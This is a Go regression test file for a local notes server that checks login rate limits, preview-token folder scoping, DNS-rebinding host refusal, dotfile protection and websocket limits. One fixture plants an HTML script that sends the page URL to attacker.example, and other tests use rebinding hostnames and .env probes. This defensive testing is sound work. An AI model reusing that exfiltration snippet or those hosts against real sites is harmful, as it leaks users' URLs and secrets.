package main

// Regression tests for counterexamples to implicit invariants (found by
// invariants_test.go and review): each test states the invariant.

import (
	"encoding/json"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/gorilla/websocket"
)

// One client can use at most loginMaxFailures of a login target's shared
// budget, so a single address can't lock everyone else out.
func TestRateLimit_OneClientCantExhaustTarget(t *testing.T) {
	e := newAuthEnv(t)
	owner := e.client()
	e.login(owner)
	sh := e.createShare(owner, "hello.md", "right password", 0)
	post := func(ip, pw string) int {
		return e.do(e.client(), "POST", sh.URL+"/login", strings.NewReader(url.Values{"password": {pw}}.Encode()), map[string]string{
			"Content-Type": "application/x-www-form-urlencoded", "Origin": e.srv.URL, "Cf-Connecting-IP": ip,
		}).code
	}
	for i := 0; i < loginTargetMax; i++ {
		post("203.0.113.1", "guess")
	}
	if code := post("198.51.100.7", "right password"); code != http.StatusSeeOther {
		t.Fatalf("visitor from another address after one address's flood: %d", code)
	}
}

// A preview URL leaks with the page (a planted page can send its own URL
// anywhere with an <img>), so it opens only the previewed page's folder,
// without dot-paths.
func TestPreview_TokenOpensOnlyThePagesFolder(t *testing.T) {
	e := newAuthEnv(t)
	os.WriteFile(filepath.Join(e.root, ".env"), []byte("API_KEY=topsecret"), 0o600)
	os.WriteFile(filepath.Join(e.root, "secret.md"), []byte("TOP SECRET"), 0o644)
	os.WriteFile(filepath.Join(e.root, "evil.html"), []byte(`<script>new Image().src="https://attacker.example/?"+location.href</script>`), 0o644)
	os.WriteFile(filepath.Join(e.root, "site", ".env"), []byte("SITE_SECRET"), 0o600)
	owner := e.client()
	e.login(owner)

	root := e.previewURLOf(owner, "", "evil.html")
	rootDir := strings.TrimSuffix(root, "evil.html")
	if r := e.cookieless(rootDir + ".env"); r.code == http.StatusOK || strings.Contains(r.body, "topsecret") {
		t.Errorf("root page's token read /.env: %d", r.code)
	}
	if r := e.cookieless(rootDir + "secret.md"); r.code != http.StatusOK {
		t.Errorf("root page's token can't read its own folder: %d", r.code)
	}

	site := e.previewURLOf(owner, "", "site/index.html")
	siteDir := strings.TrimSuffix(site, "index.html")
	tokRoot := strings.TrimSuffix(siteDir, "site/")
	for name, p := range map[string]string{
		"parent file":           tokRoot + "secret.md",
		"dotfile in its folder": siteDir + ".env",
		"sibling folder":        tokRoot + "subdir/nested.md",
	} {
		if r := e.cookieless(p); r.code == http.StatusOK {
			t.Errorf("site token, %s: %d %q", name, r.code, r.body)
		}
	}
	if r := e.cookieless(siteDir + "css/style.css"); r.code != http.StatusOK {
		t.Errorf("site token, its own asset: %d", r.code)
	}
}

// Without a password, only names that can't be an attacker's domain are
// answered (DNS rebinding).
func TestLocalMode_RefusesUnknownHosts(t *testing.T) {
	setRoot(t, "testdata")
	app := newServer(serverConfig{root: rootDir, hosts: []string{"notes.example.org", ".tail1234.ts.net"}})
	srv := httptest.NewServer(app.handler())
	defer srv.Close()
	get := func(host string) int {
		req, _ := http.NewRequest("GET", srv.URL+"/api/file?path=hello.md", nil)
		req.Host = host
		req.Header.Set("Origin", "http://"+host)
		r, err := http.DefaultClient.Do(req)
		if err != nil {
			t.Fatal(err)
		}
		r.Body.Close()
		return r.StatusCode
	}
	for host, want := range map[string]int{
		"attacker.example:7777":       http.StatusForbidden,
		"localhost.attacker.example":  http.StatusForbidden,
		"127.0.0.1.nip.io:7777":       http.StatusForbidden,
		"tail1234.ts.net.evil.com":    http.StatusForbidden,
		"127.0.0.1:7777":              http.StatusOK,
		"[::1]:7777":                  http.StatusOK,
		"100.114.135.62:7777":         http.StatusOK,
		"localhost:7777":              http.StatusOK,
		"app.localhost":               http.StatusOK,
		"fedora:7777":                 http.StatusOK,
		"notes.example.org":           http.StatusOK,
		"NOTES.example.org.:80":       http.StatusOK,
		"fedora.tail1234.ts.net:7777": http.StatusOK,
	} {
		if got := get(host); got != want {
			t.Errorf("Host %s: %d, want %d", host, got, want)
		}
	}
	ws := "ws" + strings.TrimPrefix(srv.URL, "http") + "/ws"
	if conn, _, err := websocket.DefaultDialer.Dial(ws, http.Header{"Origin": {"http://attacker.example"}, "Host": {"attacker.example"}}); err == nil {
		conn.Close()
		t.Error("websocket accepted for Host attacker.example")
	}
}

// A share the owner could create can be viewed: a single-file share of a
// dotfile shows that file (and only it).
func TestShare_OfADotfile(t *testing.T) {
	e := newAuthEnv(t)
	os.WriteFile(filepath.Join(e.root, ".plan.md"), []byte("# plan"), 0o644)
	os.WriteFile(filepath.Join(e.root, ".env"), []byte("SECRET"), 0o644)
	owner := e.client()
	e.login(owner)
	sh := e.createShare(owner, ".plan.md", "", 0)
	anon := e.client()
	if r := e.get(anon, sh.URL+"/api/file?path=.plan.md"); r.code != http.StatusOK {
		t.Fatalf("shared dotfile: %d %s", r.code, r.body)
	}
	for _, p := range []string{"/api/file?path=.env", "/_raw/.env", "/api/raw?path=.env"} {
		if r := e.get(anon, sh.URL+p); r.code == http.StatusOK {
			t.Errorf("%s: %d", p, r.code)
		}
	}
}

// Every path inside the root is inside the root, also when the root is "/".
func TestWithin_FilesystemRoot(t *testing.T) {
	sep := string(os.PathSeparator)
	for _, c := range []struct {
		p, dir string
		want   bool
	}{
		{sep, sep, true},
		{sep + "etc", sep, true},
		{sep + "a" + sep + "b", sep + "a", true},
		{sep + "a", sep + "a", true},
		{sep + "ab", sep + "a", false},
		{sep + "a", sep + "a" + sep + "b", false},
	} {
		if got := within(c.p, c.dir); got != c.want {
			t.Errorf("within(%q, %q) = %v", c.p, c.dir, got)
		}
	}
	if _, err := os.Stat("/etc/hostname"); err == nil {
		if _, err := realPathInRoot("/", "/etc/hostname"); err != nil {
			t.Errorf("realPathInRoot(/): %v", err)
		}
	}
}

// A client that watched a path hears about changes to it, however it
// spelled the path.
func TestWebsocket_UncleanWatchFires(t *testing.T) {
	setRoot(t, "testdata")
	app := newServer(serverConfig{root: rootDir})
	srv := httptest.NewServer(app.handler())
	defer srv.Close()
	conn, _, err := websocket.DefaultDialer.Dial("ws"+strings.TrimPrefix(srv.URL, "http")+"/ws", nil)
	if err != nil {
		t.Fatal(err)
	}
	defer conn.Close()
	conn.WriteJSON(map[string]string{"action": "watch", "path": "./subdir//nested.md"})
	for i := 0; i < 100 && maxWatched(app.hub) == 0; i++ {
		time.Sleep(10 * time.Millisecond)
	}
	app.hub.notifyAbs(filepath.Join(rootDir, "subdir", "nested.md"))
	conn.SetReadDeadline(time.Now().Add(2 * time.Second))
	_, msg, err := conn.ReadMessage()
	if err != nil {
		t.Fatalf("no notification: %v", err)
	}
	var m map[string]string
	json.Unmarshal(msg, &m)
	if m["path"] != "subdir/nested.md" {
		t.Fatalf("got %s", msg)
	}
}

// At most maxWSClients connections, even when they arrive at once.
func TestWebsocket_CapHoldsUnderConcurrency(t *testing.T) {
	setRoot(t, "testdata")
	app := newServer(serverConfig{root: rootDir})
	srv := httptest.NewServer(app.handler())
	defer srv.Close()
	ws := "ws" + strings.TrimPrefix(srv.URL, "http") + "/ws"
	var wg sync.WaitGroup
	var mu sync.Mutex
	var conns []*websocket.Conn
	for i := 0; i < maxWSClients+100; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			if c, _, err := websocket.DefaultDialer.Dial(ws, nil); err == nil {
				mu.Lock()
				conns = append(conns, c)
				mu.Unlock()
			}
		}()
	}
	wg.Wait()
	defer func() {
		for _, c := range conns {
			c.Close()
		}
	}()
	app.hub.mu.Lock()
	n, reserved := len(app.hub.clients), app.hub.reserved
	app.hub.mu.Unlock()
	if len(conns) > maxWSClients || n > maxWSClients || reserved != 0 {
		t.Fatalf("%d connections, %d registered, %d reserved; cap %d", len(conns), n, reserved, maxWSClients)
	}
}

// Everything a listing shows can be opened: names that aren't UTF-8 (which
// JSON can't carry) are left out rather than listed under a name that
// doesn't exist.
func TestListings_SkipNonUTF8Names(t *testing.T) {
	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "caf\xe9.md"), []byte("x"), 0o644); err != nil {
		t.Skip("filesystem refuses non-UTF-8 names")
	}
	os.WriteFile(filepath.Join(dir, "ok.md"), []byte("x"), 0o644)
	sc := scope{root: dir}
	for _, ep := range []func(http.ResponseWriter, *http.Request){handleTree, handleFiles} {
		w := httptest.NewRecorder()
		ep(w, httptest.NewRequest("GET", "/api/x", nil).WithContext(withScope(t.Context(), sc)))
		if strings.Contains(w.Body.String(), "caf") || !strings.Contains(w.Body.String(), "ok.md") {
			t.Errorf("listing: %s", w.Body.String())
		}
	}
	if got := (scope{root: dir, restricted: true}).files(); len(got) != 1 || got[0] != "ok.md" {
		t.Errorf("restricted files: %q", got)
	}
}
